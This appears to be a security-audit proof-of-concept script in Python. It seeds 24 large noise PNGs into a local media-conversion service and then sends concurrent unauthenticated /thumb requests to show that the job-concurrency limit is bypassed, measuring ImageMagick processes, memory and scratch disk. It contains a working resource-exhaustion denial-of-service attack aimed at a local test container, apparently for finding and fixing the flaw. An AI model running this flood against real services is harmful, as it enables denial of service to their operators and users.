"""How many ImageMagick processes can an unauthenticated caller force at once
through the unslotted /thumb, and what does it cost the container?"""
import json, random, struct, subprocess, threading, time, urllib.request, zlib
BASE = 'http://127.0.0.1:3890'
def chunk(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
def noisy_png(side, seed):
    rnd = random.Random(seed)
    rows = b''.join(b'\0' + bytes(rnd.getrandbits(8) for _ in range(side * 3)) for _ in range(side))
    return (b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', side, side, 8, 2, 0, 0, 0))
            + chunk(b'IDAT', zlib.compress(rows, 1)) + chunk(b'IEND', b''))
def seed_output(i):
    blob = noisy_png(3500, i)
    b = 'F%d' % i
    body = b''.join(('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (b, k, v)).encode()
                    for k, v in [('out_format', 'png'), ('keep_output', 'true')])
    body += (('--%s\r\nContent-Disposition: form-data; name="file"; filename="flood%d.png"\r\n'
              'Content-Type: image/png\r\n\r\n' % (b, i)).encode() + blob + b'\r\n' + ('--%s--\r\n' % b).encode())
    return json.load(urllib.request.urlopen(urllib.request.Request(BASE + '/convert-image', data=body,
        headers={'Content-Type': 'multipart/form-data; boundary=' + b}), timeout=600))['output_filename']

N = 24
names = [seed_output(i) for i in range(N)]
print(f'seeded {N} large outputs (3500x3500 noise, ~{len(noisy_png(3500,0))/1e6:.0f} MB each)')

peak_proc = 0; peak_mem = 0.0; peak_scratch = 0; sampling = True
def sample():
    global peak_proc, peak_mem, peak_scratch
    while sampling:
        ps = subprocess.run(['docker','exec','mf-audit','ps','-eo','comm'],capture_output=True,text=True).stdout
        peak_proc = max(peak_proc, sum(1 for l in ps.splitlines() if l.strip() in ('convert','identify','ffmpeg','ffprobe')))
        st = subprocess.run(['docker','stats','--no-stream','--format','{{.MemUsage}}','mf-audit'],capture_output=True,text=True).stdout.strip()
        if st:
            try: peak_mem = max(peak_mem, float(st.split('/')[0].strip().rstrip('GiBMB').strip()) * (1024 if 'GiB' in st.split('/')[0] else 1))
            except Exception: pass
        du = subprocess.run(['docker','exec','mf-audit','du','-sm','/data/tmp'],capture_output=True,text=True).stdout.split()
        if du: peak_scratch = max(peak_scratch, int(du[0]))
        time.sleep(0.05)

threading.Thread(target=sample, daemon=True).start()
codes = []
def go(n):
    try: urllib.request.urlopen(f'{BASE}/thumb/{n}', timeout=300).read(); codes.append(200)
    except urllib.error.HTTPError as e: codes.append(e.code)
    except Exception: codes.append(-1)
threads = [threading.Thread(target=go, args=(n,)) for n in names]
t0 = time.time()
for t in threads: t.start()
for t in threads: t.join()
sampling = False; time.sleep(0.3)
print(f'\n{N} concurrent GET /thumb in {time.time()-t0:.1f}s, codes={sorted(set(codes))}')
print(f'  peak concurrent ImageMagick/ffmpeg processes : {peak_proc}   (MAX_CONCURRENT_JOBS = 1)')
print(f'  peak container memory                        : {peak_mem:.0f} MiB (limit 4096)')
print(f'  peak /data/tmp scratch                       : {peak_scratch} MB')
